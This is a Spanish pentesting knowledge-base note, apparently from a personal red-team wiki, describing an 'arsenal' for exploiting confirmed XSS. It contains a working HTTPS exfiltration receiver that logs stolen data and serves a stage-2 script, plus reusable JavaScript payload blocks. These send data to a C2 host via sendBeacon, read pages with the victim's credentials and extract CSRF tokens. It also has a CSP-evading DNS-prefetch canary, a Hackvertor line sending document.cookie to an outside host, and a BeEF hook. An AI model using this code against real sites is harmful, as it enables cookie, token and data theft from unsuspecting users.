---
tags:
  - Web/Red-Team
  - Pentesting/Explotacion
  - XSS
  - Tipo/Arsenal
Descripción: "El arsenal de explotación: infraestructura de exfiltración con TLS válido, receptores OOB, BeEF, Hackvertor y los bloques de payload reutilizables"
Fecha de actualización: 2026-12-11
Nota previa: "[[06 - Evasión de filtros XSS y ofuscación]]"
Nota siguiente: "[[08 - DOM Clobbering]]"
Area: "[[XSS Avanzado.base|XSS Avanzado]]"
---
El instrumental de **descubrimiento** está en [[08 - Herramientas para XSS]]. Esta nota cubre el otro lado: lo que hace falta para **explotar** un XSS confirmado de forma encadenada. Y aquí la herramienta principal es el JavaScript que escribes tú, así que la mitad de la nota son los bloques reutilizables.

# Infraestructura de exfiltración

Todo este sub-tema gira en torno a recibir datos del navegador de la víctima. Tres opciones, con criterios distintos:

| Opción | Cuándo | Limitación |
| - | - | - |
| **Receptor propio** (VPS + dominio + Let's Encrypt) | Vas a iterar el exploit, necesitas servir el *stage 2* y registrar cuerpos `POST` | Hay que montarlo; tu dominio queda en los logs del cliente |
| **`interactsh`** | Solo necesitas confirmar que algo ejecutó; quieres el canal **DNS** | No recibe cuerpos grandes ni sirve el stage 2 |
| **`Burp Collaborator`** | Igual que el anterior, integrado en Burp y con correlación automática | Requiere Burp Pro |

## El receptor, con lo que hace falta de verdad

```python
# receptor.py — HTTPS con cert real, registra cuerpo y cabeceras, y sirve el stage 2
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
import ssl, datetime, pathlib

STAGE2 = pathlib.Path('stage2.js')

class H(BaseHTTPRequestHandler):
    def _log(self, body=b''):
        with open('loot.log', 'ab') as f:
            f.write(f"\n=== {datetime.datetime.now().isoformat()} {self.command} {self.path}\n".encode())
            f.write(f"{self.headers}".encode() + b"\n" + body + b"\n")

    def do_GET(self):
        self._log()
        if self.path.startswith('/s'):                     # stage 2
            js = STAGE2.read_bytes()
            self.send_response(200)
            self.send_header('Content-Type', 'application/javascript')
            self.send_header('Access-Control-Allow-Origin', '*')
            self.end_headers(); self.wfile.write(js)
        else:
            self.send_response(204); self.end_headers()    # 204: sin cuerpo, invisible

    def do_POST(self):
        self._log(self.rfile.read(int(self.headers.get('Content-Length', 0))))
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin', '*')   # imprescindible: ver abajo
        self.end_headers()

    def do_OPTIONS(self):                                  # responder al preflight
        self.send_response(204)
        self.send_header('Access-Control-Allow-Origin', '*')
        self.send_header('Access-Control-Allow-Headers', '*')
        self.end_headers()

    def log_message(self, *a): pass

srv = ThreadingHTTPServer(('0.0.0.0', 443), H)
ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_SERVER)
ctx.load_cert_chain('fullchain.pem', 'privkey.pem')        # Let's Encrypt
srv.socket = ctx.wrap_socket(srv.socket, server_side=True)
srv.serve_forever()
```

Tres detalles que hacen que funcione y que casi todo el material de laboratorio omite:

- <mark style="background: #FF5582A6;">**Certificado válido, no autofirmado.**</mark> Un `fetch` desde la página de la víctima hacia un TLS no confiable falla **en silencio**: no hay prompt, no hay nada que la víctima pueda aceptar. Tu exfiltración simplemente no llega y te pasas una hora depurando el payload. Dominio propio + Let's Encrypt, o un colaborador.
- **`Access-Control-Allow-Origin: *` en el receptor.** Un `fetch` cross-origin sin CORS en la respuesta aborta con error. No necesitas leer la respuesta, pero el navegador sí comprueba la política: sin esa cabecera, el `await` lanza y mata el resto del payload. Alternativa sin CORS: `navigator.sendBeacon()` o `new Image().src`, que no exigen leer nada.
- <mark style="background: #FFB8EBA6;">**Responder al `OPTIONS`.**</mark> Si exfiltras con `Content-Type: application/json`, el navegador manda un preflight primero. Si tu receptor no lo contesta, no llega nada.

## `interactsh`: cuando solo necesitas la señal

```shell-session
$ interactsh-client -v
[INF] Listing 1 payload for OOB Testing
[INF] c8rj2q3s0kgl5sm1abcdefghij.oast.pro
```

Ese dominio da callbacks por **HTTP, DNS, SMTP y LDAP**. El canal DNS es el valioso: <mark style="background: #ADCCFFA6;">una resolución DNS atraviesa una CSP que bloquea `connect-src` e `img-src`</mark>, porque ninguna directiva de *fetch* cubre la resolución de nombres.

```javascript
// Canario que funciona contra CSP restrictiva: solo resuelve un nombre
const l = document.createElement('link');
l.rel = 'dns-prefetch';
l.href = '//' + btoa(document.domain).replace(/=/g,'') + '.c8rj2q3s.oast.pro';
document.head.appendChild(l);
```

> [!warning]+ El DNS es lo más silencioso para el usuario y lo más ruidoso para el SOC
> No hay ventana, no hay petición visible, la víctima no nota nada. Pero <mark style="background: #FF5582A6;">el resolver corporativo registra cada consulta, y un subdominio aleatorio bajo un dominio de OAST es exactamente el patrón que los detectores de exfiltración por DNS buscan</mark>. Elegir el canal es elegir a quién se lo escondes. Ver [[12 - Detección y telemetría de XSS]].

# Bloques de payload reutilizables

Esto es el verdadero arsenal. Cuatro funciones que cubren el 90 % de lo que se escribe en una explotación:

```javascript
const C2 = 'https://x.yz';

// 1) Exfiltrar cualquier cosa, con base64 correcto para UTF-8
const out = (tag, data) => navigator.sendBeacon(C2 + '/log',
  JSON.stringify({tag, u: location.href, d: btoa(unescape(encodeURIComponent(String(data))))}));

// 2) Pedir una página del origen y devolver su DOM parseado
const get = async (p) => new DOMParser().parseFromString(
  await (await fetch(p, {credentials: 'include'})).text(), 'text/html');

// 3) Sacar el token CSRF, probando los tres patrones habituales
const csrf = async (p = location.pathname) => {
  const d = await get(p);
  return d.querySelector('[name*=csrf],[name*=token]')?.value
      ?? d.querySelector('meta[name*=csrf]')?.content
      ?? document.cookie.match(/(?:XSRF|CSRF)[-_]TOKEN=([^;]+)/)?.[1];
};

// 4) Sondear un endpoint y reportar lo que se pueda saber de él
const probe = async (u, opt = {}) => {
  const t0 = performance.now();
  try {
    const r = await fetch(u, opt);
    return `${r.status} ${r.type} ${Math.round(performance.now()-t0)}ms ${(await r.text()).slice(0,300)}`;
  } catch (e) { return `ERR ${e.name} ${Math.round(performance.now()-t0)}ms`; }
};
```

`sendBeacon` en lugar de `fetch` para exfiltrar por una razón concreta: <mark style="background: #8000E1A6;">el navegador se compromete a enviarlo incluso si la página se descarga a continuación</mark>, lo que resuelve parte del problema de [[00 - Introducción a la explotación XSS avanzada|la vida útil del payload]]. Un `fetch` en vuelo cuando la víctima cambia de página se cancela; un beacon, no.

# Post-explotación del navegador: BeEF

<mark style="background: #FFB8EBA6;">`BeEF` engancha el navegador vía un XSS y abre un panel de control</mark> con módulos: fingerprinting del navegador y de la red, keylogging, falsas notificaciones, falsos prompts de HTTP Basic, escaneo de la red interna.

```shell-session
$ ./beef
[*] Hook: <script src="http://<ip>:3000/hook.js"></script>
[*] UI URL: http://<ip>:3000/ui/panel
```

Para qué sirve realmente y para qué no:

- **Sí**: demos de impacto en un red team o ante dirección, donde ver el navegador de alguien controlado en vivo comunica lo que un informe no; y los módulos de ingeniería social, que están hechos y probados.
- <mark style="background: #FF5582A6;">**No** en bug bounty</mark>: `hook.js` está firmado por todos los EDR y WAF desde hace una década, el tráfico de polling es constante y evidente, y el panel asume que puedes servir HTTP sin TLS. Para un hallazgo basta un payload a medida de veinte líneas, que además no deja un IOC conocido.

# Ofuscación: Hackvertor

<mark style="background: #FFB86CA6;">`Hackvertor`</mark> (extensión de Burp, de Gareth Heyes) aplica codificaciones con etiquetas inline **dentro** de la petición en Repeater, y se **anidan** — que es justo lo que necesita el modelo de capas de [[06 - Evasión de filtros XSS y ofuscación|la evasión]]:

```text
<@urlencode><@dec_entities>alert(document.domain)<@/dec_entities><@/urlencode>
<@base64>fetch('//x.yz/?c='+document.cookie)<@/base64>
<@hex_entities><svg onload=alert(1)><@/hex_entities>
```

Convierte media hora de recodificar a mano en dos minutos de iteración. Es la herramienta que más rinde de todo el arsenal de evasión.

# Lo demás, por si hace falta

- **DOM Invader** (Burp): además de sinks, detecta [[08 - DOM Clobbering|clobbering]] y [[09 - Prototype Pollution hacia XSS|prototype pollution]] automáticamente, con el gadget ya identificado. La [[05 - DOM Invader v3|v3 de diciembre de 2026]] añade confirmación del hallazgo (`Confirmed` / `Not confirmed` / `Cant confirm`), veredicto de CSP y Trusted Types **por sink**, escaneo de parámetros de URL carácter a carácter, y una API de comandos para orquestarla desde fuera.
- **CSP Evaluator** y **CSPBypass**: el flujo de [[05 - Bypass de CSP]]. Primer paso ante cualquier política.
- **Caido**: alternativa a Burp más ligera, con buen flujo de reenvío y scripting en Rust/TS. Útil cuando Burp pesa demasiado para una sesión larga.
- **Hospedaje del stage 2**: un VPS con dominio propio es lo más controlable. Un *tunnel* (`cloudflared`, `ngrok`) sirve para una prueba rápida pero deja el nombre del servicio en los logs del cliente y a veces está bloqueado por política corporativa.

# El mapa completo

```text
Descubrir (básico): gau/katana → kxss → Dalfox → DOM Invader → ezXSS
        │
        ▼
Explotar (avanzado): payload a medida (fetch/async)
        ├─ exfil    → receptor propio con TLS / interactsh / sendBeacon
        ├─ CSP      → CSP Evaluator / CSPBypass / robo de nonce
        ├─ filtros  → Hackvertor / mXSS
        ├─ persist. → iframe contenedor / Service Worker
        └─ demo     → BeEF (solo red team)
```

<mark style="background: #8000E1A6;">La explotación avanzada de XSS es programación de payloads a medida</mark>: las herramientas asisten —ofuscar, recibir datos, evaluar la CSP—, pero el núcleo lo escribes tú. Por eso los bloques reutilizables de arriba valen más que cualquier framework.

Tres vectores que atacan el XSS a través de las abstracciones de la web moderna amplían el sub-tema: [[08 - DOM Clobbering]], [[09 - Prototype Pollution hacia XSS]] y [[10 - XSS en frameworks modernos]].

> [!info]+ Fuentes y repos
> - [BeEF](https://github.com/beefproject/beef) · [Hackvertor](https://github.com/hackvertor/hackvertor) · [interactsh](https://github.com/projectdiscovery/interactsh)
> - [MDN — `navigator.sendBeacon()`](https://developer.mozilla.org/en-US/docs/Web/API/Navigator/sendBeacon) — por qué sobrevive a la descarga de la página.
> - [CSP Evaluator](https://csp-evaluator.withgoogle.com/) · [CSPBypass](https://github.com/renniepak/CSPBypass) · [Caido](https://caido.io/)
